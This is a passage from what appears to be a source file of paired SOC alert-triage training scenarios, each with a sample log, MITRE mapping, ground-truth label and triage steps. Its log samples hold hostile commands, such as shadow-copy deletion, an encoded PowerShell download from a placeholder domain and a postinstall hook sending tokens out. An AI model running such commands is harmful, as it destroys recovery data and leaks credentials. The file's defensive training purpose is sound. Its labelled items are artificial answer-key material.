    titles: ['Critical ISO 20022 format-migration test triggered checksum alert CHG-{n2}', 'Quarterly payment-switch DR cutover — schema canonicalization diff', 'Signed DR reconciliation replay flagged by payload integrity rule', 'Authorized UTF-8 normalization patch caused post-approval hash diff'],
    description: 'During the quarterly DR payment-switch failover CHG-{n2} at {company}, {n1} test-clearing ISO 20022 messages triggered a checksum mismatch strictly because the DR node reformatted trailing whitespace in RemittanceInfo. Creditor IBANs, amounts, and BIC codes remained byte-identical under dual CISO/Treasury sign-off.',
    rawLog: 'ts={sha8} corebank rule=CB-ISO20022-INTEGRITY-DRIFT msg_type="pacs.008" changed_field="RmtInf.whitespace" iban_unchanged=true ticket="CHG-{n2}" env="dr-rehearsal" count={n1} host={host}',
    mitreId: 'T1565.002', mitreName: 'Data Manipulation: Transmitted Data Manipulation', mitreTactic: 'Impact',
    triageGuide: 'Critical severity does NOT guarantee True Positive — verify the XML diff field-by-field! Confirm creditor IBAN and amount are unchanged, validate CHG-{n2}, and recommend canonical XML hashing to eliminate this alert class.',
    why: 'Whitespace-only normalization diff in a DR rehearsal with unchanged IBANs and treasury sign-off proves benign failover noise even at Critical severity.',
    actions: ['Inspect XML diff to confirm IBAN and amount unchanged', 'Verify CHG-{n2} DR approval window', 'Confirm environment tag is dr-rehearsal', 'Recommend XML canonicalization before hashing'],
  },

  // ---------------- 10. Low-rate API BOLA / IDOR scraping (LOW TP!) ----------------
  {
    key: 'p2-api-bola-scraping', type: 'API BOLA Scraping', source: 'API Gateway', severity: 'Low', weight: 3,
    levels: ['L2'], truth: 'True Positive', intel: 'malicious', frequency: 'rare',
    meta: { category: 'Application & API Security', rule: 'API-BOLA-SEQUENTIAL-ENUM', zone: 'Customer REST API', role: 'Public API gateway', confidence: 'Medium', device: 'Kong access + authz telemetry' },
    titles: ['Low-rate sequential object ID requests crossing customer tenant boundary', 'Account {user} polled {n1} sequential invoice IDs returning 200 OK', 'Slow IDOR enumeration stayed under rate-limit threshold from {ext}', 'Single token read cross-tenant customer records over {mins} minutes'],
    description: 'Kong API Gateway logs at {company} show a single customer bearer token from {ext} steadily requesting GET /v2/invoices/:id for {n1} sequential IDs over {mins} minutes — staying just under burst rate limits. HTTP 200 responses returned records owned by multiple distinct tenant IDs, indicating an active Broken Object Level Authorization (BOLA) scrape.',
    rawLog: 'ts={sha8} apigw rule=API-BOLA-SEQUENTIAL-ENUM route="/v2/invoices/:id" src_ip={ext} token_owner={user} req_count={n1} distinct_tenants=14 status_200=true duration_min={mins} host={host}',
    mitreId: 'T1190', mitreName: 'Exploit Public-Facing Application', mitreTactic: 'Initial Access',
    triageGuide: 'Rate-limit-evading BOLA scrapes often show up as Low severity — check distinct_tenants! Revoke the scraping token, hot-patch tenant ownership checks on /v2/invoices/:id, and determine how many customer records exited.',
    why: 'One bearer token receiving HTTP 200 responses across 14 unrelated tenant IDs proves unauthorized cross-tenant data access despite Low alert severity.',
    actions: ['Revoke the abusing API token and block {ext}', 'Escalate emergency AppSec fix for object-level tenant authorization', 'Count unique exposed customer invoices for breach assessment', 'Sweep other /v2/* endpoints for cross-tenant 200s'],
  },
  {
    key: 'p1-api-partner-sync-btp', type: 'API BOLA Scraping', source: 'API Gateway', severity: 'Low', weight: 3,
    levels: ['L1'], truth: 'Benign True Positive', intel: 'clean', frequency: 'uncommon',
    meta: { category: 'Application & API Security', rule: 'API-BOLA-SEQUENTIAL-ENUM', zone: 'Partner API', role: 'B2B ERP connector', confidence: 'High', device: 'Kong access + authz telemetry' },
    titles: ['ERP sync service paginated invoice IDs within assigned tenant', 'Authorized partner connector pulled nightly ledger delta', 'Sequential invoice GETs scoped strictly to owning tenant ID', 'Scheduled reconciliation job ran on {host} — single tenant'],
    description: 'Kong API logs at {company} logged {n1} sequential GET /v2/invoices/:id calls from the contracted ERP billing connector. Every HTTP 200 response belonged strictly to that single customer tenant ID with mTLS client authentication matching the partner allowlist.',
    rawLog: 'ts={sha8} apigw rule=API-BOLA-SEQUENTIAL-ENUM route="/v2/invoices/:id" actor="erp-sync-bot" req_count={n1} distinct_tenants=1 mtls_valid=true status_200=true host={host}',
    mitreId: 'T1190', mitreName: 'Exploit Public-Facing Application', mitreTactic: 'Initial Access',
    triageGuide: 'Check distinct_tenants=1 and verify valid mTLS partner certificate before closing.',
    why: 'Single-tenant scoping plus valid mTLS identity separates expected ERP pagination from BOLA scraping.',
    actions: ['Verify distinct_tenants equals 1', 'Confirm valid partner mTLS certificate', 'Confirm caller IP matches allowlist', 'Tune rule to require distinct_tenants > 1'],
  },

  // ---------------- 11. DCSync vs Purple-team validation (CRITICAL BTP twin!) ----------------
  {
    key: 'p2-dcsync-rogue-workstation', type: 'DCSync Replication', source: 'SIEM', severity: 'Critical', weight: 3,
    levels: ['L2'], truth: 'True Positive', intel: 'malicious', frequency: 'rare',
    meta: { category: 'Identity Security', rule: 'AD-DCSYNC-NON-DC-HOST', zone: 'Active Directory Tier-0', role: 'Domain controller', confidence: 'High', device: 'Windows Event 4662 watch' },
    titles: ['Directory replication rights abused from non-DC workstation {host}', 'Event 4662 Replicating Directory Changes All from {user} outside DC subnet', 'Potential DCSync credential dump targeting krbtgt on dc-01', 'Non-controller host requested AD secret replication from {ext}'],
    description: 'Domain controller dc-01 at {company} logged Windows Event 4662 requesting DS-Replication-Get-Changes-All (GUID 1131f6ad-...) from workstation {host} under {user} with zero authorized AD migration or purple-team window. Minutes prior, the same account ran LDAP enumeration queries for privileged groups.',
    rawLog: 'ts={sha8} winevt rule=AD-DCSYNC-NON-DC-HOST event_id=4662 target="dc-01" guid="1131f6ad-9c07-11d1-f79f-00c04fc2dcd2" src_host={host} user={user} authorized_exercise=false src_ip={ext}',
    mitreId: 'T1003.006', mitreName: 'OS Credential Dumping: DCSync', mitreTactic: 'Credential Access',
    triageGuide: 'DCSync from a workstation means full AD domain compromise risk. Trigger IR containment immediately, isolate {host}, revoke replication ACLs, execute double krbtgt reset procedure, and rotate privileged Tier-0 accounts.',
    why: 'Only Domain Controllers and sanctioned sync engines (e.g. Entra Connect) should ever invoke DS-Replication-Get-Changes-All.',
    actions: ['Declare Tier-0 AD incident and isolate {host}', 'Audit and strip rogue replication ACL entries', 'Execute staged double krbtgt password reset', 'Sweep Tier-0 admin logins and golden-ticket anomalies'],
  },
  {
    key: 'p1-purple-team-dcsync-btp', type: 'DCSync Replication', source: 'SIEM', severity: 'Critical', weight: 3,
    levels: ['L1', 'L2'], truth: 'Benign True Positive', intel: 'clean', frequency: 'uncommon',
    meta: { category: 'Identity Security', rule: 'AD-DCSYNC-NON-DC-HOST', zone: 'Lab/Purple exercise', role: 'Authorized red team', confidence: 'High', device: 'Windows Event 4662 watch' },
    titles: ['Authorized purple-team DCSync test fired dc-01 rule under EX-{n2}', 'Scheduled red-team AD validation triggered Event 4662 alert', 'Signed CISO-approved purple exercise ran replication test on {host}', 'Detection verification drill EX-{n2}: simulated DCSync executed'],
    description: 'During the CISO-signed quarterly purple-team exercise EX-{n2} at {company}, the named operator account {user} ran an authorized DCSync detection-validation query from dedicated test host {host} inside the scheduled 14:00–15:00 window targeting test OU credentials only.',
    rawLog: 'ts={sha8} winevt rule=AD-DCSYNC-NON-DC-HOST event_id=4662 target="dc-01" src_host={host} user={user} authorized_exercise=true roe_ticket="EX-{n2}" scope="test-ou-only" ciso_approved=true',
    mitreId: 'T1003.006', mitreName: 'OS Credential Dumping: DCSync', mitreTactic: 'Credential Access',
    triageGuide: 'Confirm ROE ticket EX-{n2}, verify exact source host + operator + time window match the signed plan, confirm scope stayed inside the test OU, and log detection timing (do NOT blindly suppress without verifying every field!).',
    why: 'A signed Rules of Engagement ticket matching host, operator, and time window makes even a Critical DCSync alert a Benign True Positive — proving why analysts must verify context, never just severity.',
    actions: ['Verify signed ROE ticket EX-{n2} independently', 'Confirm source host and operator match ROE', 'Check no unplanned hosts fired the rule', 'Record detection latency for purple-team scorecard'],
  },

  // ---------------- 12. Ransomware canary drill (CRITICAL BTP twin!) ----------------
  {
    key: 'p2-edr-ransom-prestage-tp', type: 'Ransomware Prestage', source: 'EDR', severity: 'Critical', weight: 3,
    levels: ['L1', 'L2'], truth: 'True Positive', intel: 'malicious', frequency: 'rare',
    meta: { category: 'Endpoint Security', rule: 'EDR-VSS-AND-CANARY-TRIP', zone: 'File servers', role: 'Production SMB host', confidence: 'High', device: 'EDR ransomware shield' },
    titles: ['vssadmin shadow deletion followed by canary file modification on {host}', 'Recovery backups purged and honey-share encrypted by {user}', 'Pre-encryption sequence tripped canary + wbadmin delete catalog', 'Mass rename burst + shadow-copy wipe detected on {host}'],
    description: 'EDR on {host} at {company} logged vssadmin delete shadows /all /quiet followed 9 seconds later by rapid renaming of canary documents inside the finance share under {user} originating from SMB peer {ext}. No maintenance ticket exists and the parent binary is unsigned in %ProgramData%.',
    rawLog: 'ts={sha8} edr rule=EDR-VSS-AND-CANARY-TRIP host={host} user={user} cmd="vssadmin delete shadows /all /quiet" canary_tripped=true unsigned_parent=true ticket=none peer_ip={ext}',
    mitreId: 'T1490', mitreName: 'Inhibit System Recovery', mitreTactic: 'Impact',
    triageGuide: 'Shadow-copy deletion plus active canary hits means encryption is actively underway. Isolate {host} immediately, sever SMB access from {ext}, protect immutable backups, and escalate to the Ransomware IR playbook.',
    why: 'Unsigned parent binary deleting volume shadows and altering canary files simultaneously with no ticket is unmistakable active ransomware.',
    actions: ['Isolate {host} immediately at EDR and firewall', 'Disable compromised account {user} and kill SMB sessions from {ext}', 'Verify immutable backup vault integrity', 'Sweep fleet for same hash and shadow-copy commands'],
  },
  {
    key: 'p1-edr-ransom-canary-btp', type: 'Ransomware Prestage', source: 'EDR', severity: 'Critical', weight: 3,
    levels: ['L1'], truth: 'Benign True Positive', intel: 'clean', frequency: 'uncommon',
    meta: { category: 'Endpoint Security', rule: 'EDR-VSS-AND-CANARY-TRIP', zone: 'DR test share', role: 'Ransomware readiness drill', confidence: 'High', device: 'EDR ransomware shield' },
    titles: ['Quarterly ransomware canary readiness drill tripped alert CHG-{n2}', 'Authorized EDR simulator tested honey-share alert routing on {host}', 'Signed tabletop drill ran safe canary touch — zero shadows deleted', 'Approved detection-engineering validation under CHG-{n2}'],
    description: 'At {company}, detection engineering ran the approved quarterly ransomware-readiness simulator on isolated test share {host} under change CHG-{n2}. The signed test binary touched synthetic canary files only, issued zero vssadmin/wbadmin deletion commands, and verified SOC paging latency.',
    rawLog: 'ts={sha8} edr rule=EDR-VSS-AND-CANARY-TRIP host={host} user={user} binary="canary-drill-signed.exe" shadow_deleted=false canary_tripped=true ticket="CHG-{n2}" env="isolated-test"',
    mitreId: 'T1490', mitreName: 'Inhibit System Recovery', mitreTactic: 'Impact',
    triageGuide: 'Confirm shadow_deleted=false, check the signed simulator hash against CHG-{n2}, verify isolation of the test share, and log pager response time.',
    why: 'Signed drill utility on an isolated share with zero recovery deletion proves Critical readiness test — not live ransomware.',
    actions: ['Verify CHG-{n2} approval and drill window', 'Confirm shadow_deleted=false and zero real files touched', 'Record alert-to-triage response time', 'Close as authorized readiness test'],
  },

  // ---------------- 13. Low-and-slow DNS TXT staging beacon (INFO TP!) ----------------
  {
    key: 'p2-dns-slow-txt-staging', type: 'Slow DNS Beacon', source: 'DNS Security', severity: 'Info', weight: 3,
    levels: ['L2'], truth: 'True Positive', intel: 'malicious', frequency: 'rare',
    meta: { category: 'Network Security', rule: 'DNS-TXT-LOW-SLOW-ENTROPY', zone: 'Egress DNS', role: 'Corporate resolver', confidence: 'Low', device: 'DNS query entropy sensor' },
    titles: ['Info: periodic high-entropy TXT lookups every {mins}m from {host}', 'Low-rate base32 subdomain TXT queries to newly registered {domain}', 'Subtle DNS TXT tasking beacon observed off-hours from {host}', 'Single host polled hex-labeled TXT records on {domain}'],
    description: 'Informational DNS analytics at {company} flagged {host} issuing exactly one high-entropy base32 subdomain TXT lookup every {mins} minutes (jitter <4%) to newly registered domain {domain}. Because volume stayed below 15 queries/hour, threshold rules never paged — yet TXT replies return consistent 180-byte encoded payloads.',
    rawLog: 'ts={sha8} dns rule=DNS-TXT-LOW-SLOW-ENTROPY host={host} qtype=TXT qname="{sha8}.s.{domain}" interval_min={mins} jitter_pct=3 entropy=4.7 reply_bytes=180 domain_age_days=5',
    mitreId: 'T1071.004', mitreName: 'Application Layer Protocol: DNS', mitreTactic: 'Command and Control',
    triageGuide: 'Low-and-slow beacons deliberately live in Info-severity logs! High Shannon entropy (4.7), low jitter (3%), 5-day-old domain, and fixed 180-byte TXT replies identify an active C2 staging channel. Pivot to process lineage on {host}.',
    why: 'Even at Info severity, periodic high-entropy TXT queries with <4% jitter to a 5-day-old domain returning encoded blobs are a real True Positive.',
    actions: ['Identify the process issuing DNS TXT queries on {host}', 'Block {domain} and sinkhole historical queries', 'Capture memory/EDR triage package from {host}', 'Check other endpoints querying any subdomain of {domain}'],
  },
  {
    key: 'p1-dns-spf-dmarc-lookup-fp', type: 'Slow DNS Beacon', source: 'DNS Security', severity: 'Info', weight: 3,
    levels: ['L1'], truth: 'False Positive', intel: 'clean', frequency: 'uncommon',
    meta: { category: 'Network Security', rule: 'DNS-TXT-LOW-SLOW-ENTROPY', zone: 'Mail relay DNS', role: 'SEG SPF/DKIM validator', confidence: 'High', device: 'DNS query entropy sensor' },
    titles: ['Info: TXT lookup pattern came from mail-gateway SPF/DKIM checks', 'DKIM selector TXT queries flagged by entropy sensor', 'Mail relay resolving inbound _dmarc TXT records triggered rule', 'Periodic SPF validation TXT burst on {host}'],
    description: 'The periodic TXT lookup alert on {host} originated from the corporate Secure Email Gateway performing standard inbound SPF, DKIM (_domainkey), and _dmarc validation queries for legitimate SaaS senders. All domains are >3 years old with standard policy strings.',
    rawLog: 'ts={sha8} dns rule=DNS-TXT-LOW-SLOW-ENTROPY host={host} qtype=TXT qname="_dmarc.salesforce.com" role="mail-gateway" entropy=3.1 domain_age_days=4200 reply="v=DMARC1; p=reject"',
    mitreId: 'T1071.004', mitreName: 'Application Layer Protocol: DNS', mitreTactic: 'Command and Control',
    triageGuide: 'Confirm the client host is the SEG mail relay and queried labels follow _dmarc/_domainkey syntax on established domains before tuning the rule.',
    why: 'Established domains returning plaintext DMARC/DKIM policy records from the mail relay are textbook email-authentication DNS traffic.',
    actions: ['Verify source host is the mail gateway', 'Confirm TXT reply starts with v=DMARC1 or v=spf1', 'Exclude mail-relay _dmarc/_domainkey lookups from beacon entropy alert', 'Tune allowlist and close as mail-relay validation'],
  },

  // ---------------- 14. WMI EventConsumer persistence ----------------
  {
    key: 'p2-persist-wmi-event-sub', type: 'WMI Persistence', source: 'EDR', severity: 'High', weight: 3,
    levels: ['L2'], truth: 'True Positive', intel: 'malicious', frequency: 'rare',
    meta: { category: 'Persistence', rule: 'EDR-WMI-FILTER-CONSUMER-BIND', zone: 'Windows endpoints', role: 'Fileless persistence', confidence: 'High', device: 'Sysmon 19-21 / EDR WMI' },
    titles: ['WMI __FilterToConsumerBinding created executing encoded script on {host}', 'Fileless WMI CommandLineEventConsumer added by {user}', 'Permanent WMI subscription registered outside SCCM on {host}', 'Sysmon Event 21 linked logon trigger to PowerShell consumer'],
    description: 'EDR/Sysmon Events 19–21 on {host} at {company} captured a new permanent WMI subscription binding a system-uptime timer filter to a CommandLineEventConsumer launching hidden powershell.exe pulling content from {domain}. The subscription creator is {user} outside any SCCM or Intune deployment window.',
    rawLog: 'ts={sha8} edr rule=EDR-WMI-FILTER-CONSUMER-BIND host={host} user={user} event_id=21 consumer="CommandLineEventConsumer" payload="powershell -enc ... {domain}" sccm_managed=false',
    mitreId: 'T1546.003', mitreName: 'Event Triggered Execution: WMI Event Subscription', mitreTactic: 'Persistence',
    triageGuide: 'Permanent WMI subscriptions survive reboots with zero files in Startup or Run keys. Export the CIM filter/consumer for evidence, delete the binding, isolate {host}, and sweep root\\subscription across the fleet.',
    why: 'A non-SCCM CommandLineEventConsumer firing encoded PowerShell to an external domain is fileless adversary persistence.',
    actions: ['Capture CIM objects from root\\subscription before removal', 'Delete malicious Filter, Consumer, and Binding', 'Isolate {host} and trace initial execution vector', 'Fleet-hunt root\\subscription for matching consumer names'],
  },
  {
    key: 'p1-persist-sccm-wmi-btp', type: 'WMI Persistence', source: 'EDR', severity: 'Medium', weight: 3,
    levels: ['L1'], truth: 'Benign True Positive', intel: 'clean', frequency: 'uncommon',
    meta: { category: 'Persistence', rule: 'EDR-WMI-FILTER-CONSUMER-BIND', zone: 'Managed endpoints', role: 'SCCM/MECM agent', confidence: 'High', device: 'Sysmon 19-21 / EDR WMI' },
    titles: ['SCCM compliance baseline created WMI consumer under CHG-{n2}', 'Microsoft Endpoint Manager registered known inventory subscription', 'Signed CcmExec process wrote standard WMI event filter', 'Scheduled agent update added compliance hook on {host}'],
    description: 'WMI subscription telemetry on {host} came from the signed Microsoft Configuration Manager agent (CcmExec.exe) registering its standard hardware-inventory compliance consumer under deployment change CHG-{n2}, referencing only local CCM namespaces with zero external network commands.',
    rawLog: 'ts={sha8} edr rule=EDR-WMI-FILTER-CONSUMER-BIND host={host} parent="CcmExec.exe" sig="Microsoft Corp valid" consumer="SCM Event Log Consumer" sccm_managed=true ticket="CHG-{n2}"',
    mitreId: 'T1546.003', mitreName: 'Event Triggered Execution: WMI Event Subscription', mitreTactic: 'Persistence',
    triageGuide: 'Confirm parent process CcmExec.exe has a valid Microsoft signature and the consumer targets internal CCM namespaces only.',
    why: 'Signed MECM agent creating its standard inventory consumer inside a change window is expected Windows endpoint management.',
    actions: ['Verify CcmExec.exe path and signature', 'Confirm consumer invokes zero external URLs/encoded scripts', 'Link to CHG-{n2}', 'Close as benign management activity'],
  },

  // ---------------- 15. HKCU COM hijack persistence ----------------
  {
    key: 'p2-persist-chrome-com-hijack', type: 'COM Hijack Persist', source: 'EDR', severity: 'Medium', weight: 3,
    levels: ['L2'], truth: 'True Positive', intel: 'malicious', frequency: 'rare',
    meta: { category: 'Persistence', rule: 'EDR-HKCU-CLSID-DLL-HIJACK', zone: 'User registry hive', role: 'Browser/Explorer DLL load', confidence: 'Medium', device: 'EDR registry monitor' },
    titles: ['HKCU CLSID InprocServer32 redirected to writable user DLL on {host}', 'COM hijacking entry added under HKCU\\Software\\Classes\\CLSID', 'Explorer-loaded CLSID shadowed with unsigned DLL in AppData', 'Per-user COM override pointed to newly dropped library for {user}'],
    description: 'EDR registry monitoring on {host} detected {user} creating an HKCU\\Software\\Classes\\CLSID\\<CLSID>\\InprocServer32 override pointing to an unsigned DLL inside %APPDATA%\\LocalCache\\ that shadows a standard Windows Shell COM object. The DLL was created 3 minutes earlier with Mark-of-the-Web.',
    rawLog: 'ts={sha8} edr rule=EDR-HKCU-CLSID-DLL-HIJACK host={host} user={user} hive="HKCU" target_dll="%APPDATA%\\LocalCache\\sync{n3}.dll" signed=false motw=true',
    mitreId: 'T1546.015', mitreName: 'Event Triggered Execution: Component Object Model Hijacking', mitreTactic: 'Persistence',
    triageGuide: 'HKCU CLSID overrides take precedence over HKLM without admin rights — a stealthy user-land persistence trick. Quarantining the DLL and removing the HKCU key evicts the loader; pivot on the DLL hash across the estate.',
    why: 'Unsigned, MOTW-tagged DLL in %APPDATA% overriding a system CLSID in HKCU is classic non-admin COM hijacking.',
    actions: ['Export HKCU CLSID key and collect target DLL for analysis', 'Delete the HKCU override and quarantine the DLL', 'Trace the process that wrote the DLL 3 minutes prior', 'Sweep fleet for the DLL hash and CLSID key'],
  },
  {
    key: 'p1-persist-devtool-ext-btp', type: 'COM Hijack Persist', source: 'EDR', severity: 'Medium', weight: 3,
    levels: ['L1'], truth: 'Benign True Positive', intel: 'clean', frequency: 'uncommon',
    meta: { category: 'Persistence', rule: 'EDR-HKCU-CLSID-DLL-HIJACK', zone: 'Developer laptops', role: 'Shell overlay plugin', confidence: 'High', device: 'EDR registry monitor' },
    titles: ['Per-user OneDrive/Git shell overlay registered signed CLSID DLL', 'Approved desktop tool added HKCU COM icon handler on {host}', 'Valid Microsoft-signed DLL written under Program Files per-user path', 'Developer IDE installer registered signed shell extension'],
    description: 'On {host}, {user} updated the approved per-user desktop sync client under standard software catalog policy. The HKCU CLSID InprocServer32 entry points to a validly signed Microsoft/vendor DLL inside the standard Local\\Programs directory with zero Mark-of-the-Web flag.',
    rawLog: 'ts={sha8} edr rule=EDR-HKCU-CLSID-DLL-HIJACK host={host} user={user} target_dll="Local\\Programs\\GitSync\\overlay.dll" signed=true motw=false catalog_approved=true',
    mitreId: 'T1546.015', mitreName: 'Event Triggered Execution: Component Object Model Hijacking', mitreTactic: 'Persistence',
    triageGuide: 'Check DLL publisher signature, confirm MOTW is absent, and verify the parent installer belongs to the IT catalog.',
    why: 'Valid vendor-signed shell overlay from the approved catalog with no MOTW is expected desktop software behavior.',
    actions: ['Verify valid Authenticode signature', 'Confirm catalog approval and installer parent', 'Close as benign software update'],
  },

  // ---------------- 16. npm/PyPI postinstall credential exfil (HIGH FP twin!) ----------------
  {
    key: 'p2-supply-npm-postinstall-exfil', type: 'Package Postinstall', source: 'SCA', severity: 'High', weight: 3,
    levels: ['L1', 'L2'], truth: 'True Positive', intel: 'malicious', frequency: 'rare',
    meta: { category: 'Vulnerability', rule: 'SCA-POSTINSTALL-ENV-EXFIL', zone: 'CI/CD & dev laptops', role: 'Package install hook', confidence: 'High', device: 'SCA + build egress sensor' },
    titles: ['npm postinstall script read process.env and POSTed secrets to {domain}', 'Malicious dependency hook transmitted AWS/NPM tokens during build', 'New package version executed hidden curl inside postinstall on {host}', 'CI build leaked environment credentials via package install script'],
    description: 'During a build on {host} at {company}, newly pulled dependency version 1.4.2 triggered a postinstall script that read NPM_TOKEN and AWS_SECRET_ACCESS_KEY from process.env and sent a base64 POST to https://{domain}/collect before exiting 0. Version 1.4.1 had no install script.',
    rawLog: 'ts={sha8} sca rule=SCA-POSTINSTALL-ENV-EXFIL host={host} pkg="logger-fmt@1.4.2" hook="postinstall" env_keys_read="NPM_TOKEN,AWS_SECRET_ACCESS_KEY" egress_domain={domain} prev_had_hook=false',
    mitreId: 'T1195.001', mitreName: 'Supply Chain Compromise: Compromise Software Dependencies and Development Tools', mitreTactic: 'Initial Access',
    triageGuide: 'A patch-level bump adding a postinstall hook that reads env tokens and POSTs externally is an active supply-chain compromise. Rotate every credential present in that CI/dev environment immediately, pin back to 1.4.1, and block {domain}.',
    why: 'Sudden postinstall hook introduction accessing secrets and posting externally cannot be dismissed as telemetry.',
    actions: ['Rotate NPM_TOKEN, AWS keys, and all CI secrets exposed on {host}', 'Pin/remove logger-fmt@1.4.2 across all lockfiles', 'Block {domain} and purge compromised package from artifact cache', 'Audit every recent build that resolved version 1.4.2'],
  },
  {
    key: 'p1-supply-build-telemetry-fp', type: 'Package Postinstall', source: 'SCA', severity: 'High', weight: 3,
    levels: ['L1'], truth: 'False Positive', intel: 'clean', frequency: 'uncommon',
    meta: { category: 'Vulnerability', rule: 'SCA-POSTINSTALL-ENV-EXFIL', zone: 'Internal CI builds', role: 'CLI analytics hook', confidence: 'High', device: 'SCA + build egress sensor' },
    titles: ['Internal CLI postinstall sent anonymous build timing to approved endpoint', 'Approved open-source SDK version-check triggered SCA hook alert', 'Build telemetry POST carried zero tokens or env secrets', 'Package install hook posted timing metrics to internal collector'],
    description: 'The SCA postinstall alert on {host} fired when an approved internal CLI wrapper reported anonymous install timing and Node version to the corporate collector (metrics.corp.example). Payload inspection confirmed zero credential or environment-variable reads.',
    rawLog: 'ts={sha8} sca rule=SCA-POSTINSTALL-ENV-EXFIL host={host} pkg="@corp/cli@2.1.0" hook="postinstall" env_keys_read=none egress_domain="metrics.corp.example" approved_collector=true',
    mitreId: 'T1195.001', mitreName: 'Supply Chain Compromise: Compromise Software Dependencies and Development Tools', mitreTactic: 'Initial Access',
    triageGuide: 'Confirm env_keys_read is empty and egress hits the internal corporate collector before tuning the alert rule.',
    why: 'Zero secret/env reads and internal collector destination prove a High-severity rule False Positive — verify payload, not just hook existence.',
    actions: ['Inspect package install script source', 'Verify zero environment tokens read', 'Confirm destination is metrics.corp.example', 'Allowlist signed @corp/* internal packages'],
  },

  // ---------------- 17. B2B supplier portal bank swap ----------------
  {
    key: 'p2-vendor-portal-bank-swap', type: 'Supplier Portal ATO', source: 'SaaS', severity: 'High', weight: 3,
    levels: ['L1', 'L2'], truth: 'True Positive', intel: 'malicious', frequency: 'rare',
    meta: { category: 'Data Security', rule: 'SAAS-VENDOR-PAYOUT-MFA-SWAP', zone: 'Procurement SaaS', role: 'Supplier payout portal', confidence: 'High', device: 'SaaS audit log monitor' },
    titles: ['Supplier portal MFA reset then payout bank routing swapped in {mins}m', 'B2B vendor account changed ACH destination from {ext} — no callback', 'Vendor login from new ASN replaced bank account before settlement run', 'Procurement portal payout change flagged ahead of weekly AP batch'],
    description: 'Procurement SaaS audit logs at {company} show vendor profile V-{n3} signed in from a previously unseen IP {ext}, replaced its MFA device, and {mins} minutes later changed its ACH payout routing number ahead of tomorrow\'s AP batch. Zero callback verification record exists in AP logs.',
    rawLog: 'ts={sha8} saas rule=SAAS-VENDOR-PAYOUT-MFA-SWAP vendor_id="V-{n3}" src_ip={ext} mfa_reset=true payout_change=true gap_min={mins} ap_callback_verified=false',
    mitreId: 'T1078', mitreName: 'Valid Accounts', mitreTactic: 'Initial Access',
    triageGuide: 'MFA reset + bank-account change minutes apart before an AP payment run is classic supplier-portal takeover. Place an immediate payout hold, verify independently with the vendor using pre-registered phone numbers, and lock the portal login.',
    why: 'Chaining new ASN sign-in, MFA reset, and unverified payout change before AP settlement is direct financial fraud.',
    actions: ['Freeze payouts to vendor V-{n3} immediately', 'Verify change using pre-registered vendor phone number (NOT email)', 'Lock portal account and force fresh identity verification', 'Block {ext} and check other vendor accounts touched from it'],
  },
  {
    key: 'p1-vendor-portal-kyc-btp', type: 'Supplier Portal ATO', source: 'SaaS', severity: 'High', weight: 3,
    levels: ['L1'], truth: 'Benign True Positive', intel: 'clean', frequency: 'uncommon',
    meta: { category: 'Data Security', rule: 'SAAS-VENDOR-PAYOUT-MFA-SWAP', zone: 'Procurement SaaS', role: 'Supplier KYC update', confidence: 'High', device: 'SaaS audit log monitor' },
    titles: ['Vendor bank update completed after verified AP callback CHG-{n2}', 'Quarterly supplier treasury change passed dual KYC approval', 'Signed vendor bank letter matched portal payout edit', 'AP-verified routing update for vendor V-{n3}'],
    description: 'Vendor profile V-{n3} updated its payout bank account in the procurement portal after AP completed an out-of-band phone callback to the pre-registered CFO contact, received a signed bank confirmation letter, and logged dual approval under ticket CHG-{n2}.',
    rawLog: 'ts={sha8} saas rule=SAAS-VENDOR-PAYOUT-MFA-SWAP vendor_id="V-{n3}" mfa_reset=false payout_change=true ap_callback_verified=true signed_letter=true ticket="CHG-{n2}"',
    mitreId: 'T1078', mitreName: 'Valid Accounts', mitreTactic: 'Initial Access',
    triageGuide: 'Verify the out-of-band callback log and signed bank letter inside CHG-{n2} before releasing the hold.',
    why: 'Independent phone verification, zero MFA tampering, and signed treasury documentation prove a legitimate vendor banking update.',
    actions: ['Verify callback ticket CHG-{n2}', 'Confirm signed bank confirmation letter attached', 'Confirm zero MFA reset on the account', 'Close as AP-verified change'],
  },

  // ---------------- 18. Active KEV edge exploit probe (HIGH FP twin!) ----------------
  {
    key: 'p2-vm-kev-edge-probe-hit', type: 'KEV Edge Probe', source: 'WAF', severity: 'High', weight: 3,
    levels: ['L1', 'L2'], truth: 'True Positive', intel: 'malicious', frequency: 'rare',
    meta: { category: 'Vulnerability', rule: 'WAF-KEV-EXPLOIT-HTTP-200', zone: 'External perimeter', role: 'Public VPN / ADC edge', confidence: 'High', device: 'Cloudflare WAF + VM join' },
    titles: ['KEV exploit signature reached unpatched edge host {host} returning 200', 'Active CVE-2025-0282 probe bypassed edge rule from {ext}', 'Known-exploited payload matched vulnerable asset version in VM inventory', 'WAF saw anomalous 200 response on pre-auth RCE path from {ext}'],
    description: 'Correlation between Cloudflare WAF and vulnerability inventory at {company} shows external scanner/attacker {ext} sending a known CVE-2025-0282 exploit payload to unpatched gateway {host} and receiving HTTP 200 (not 403/404) with abnormal response bytes. VM inventory confirms the asset is currently Open/unpatched.',
    rawLog: 'ts={sha8} waf rule=WAF-KEV-EXPLOIT-HTTP-200 cve="CVE-2025-0282" host={host} src_ip={ext} action="allow" http_status=200 vm_status="Open" site={host}',
    mitreId: 'T1190', mitreName: 'Exploit Public-Facing Application', mitreTactic: 'Initial Access',
    triageGuide: 'A KEV payload hitting an unpatched host with HTTP 200 is a priority incident, not scan noise. Flip the WAF rule to block, pull gateway logs for post-exploitation webshells/persistence, run the vendor Integrity Checker Tool, and initiate emergency patching.',
    why: 'HTTP 200 from an unpatched asset matching an active KEV exploit signature demands immediate containment and compromise check.',
    actions: ['Block {ext} and enforce WAF block mode on vulnerable URI', 'Pull {host} system logs and run Integrity Checker Tool', 'Initiate emergency patch + credential/session invalidation', 'Check internal lateral traffic originating from {host}'],
  },
  {
    key: 'p1-vm-internal-exposure-fp', type: 'KEV Edge Probe', source: 'WAF', severity: 'High', weight: 3,
    levels: ['L1'], truth: 'False Positive', intel: 'clean', frequency: 'uncommon',
    meta: { category: 'Vulnerability', rule: 'WAF-KEV-EXPLOIT-HTTP-200', zone: 'Internal WAF stage', role: 'Patched edge / safe probe', confidence: 'High', device: 'Cloudflare WAF + VM join' },
    titles: ['Internal VM safe-check probe hit patched host {host}', 'Authenticated Tenable check matched exploit URI against fixed build', 'Non-destructive HTTP probe returned generic 200 redirect on {host}', 'CVE-2025-0282 signature matched URI on already-patched appliance'],
    description: 'The WAF KEV alert on {host} was triggered by the authorized internal vulnerability scanner running a non-destructive version probe during its scheduled scan window. Asset telemetry verifies the patched firmware is already installed and HTTP 200 served the generic login redirect page.',
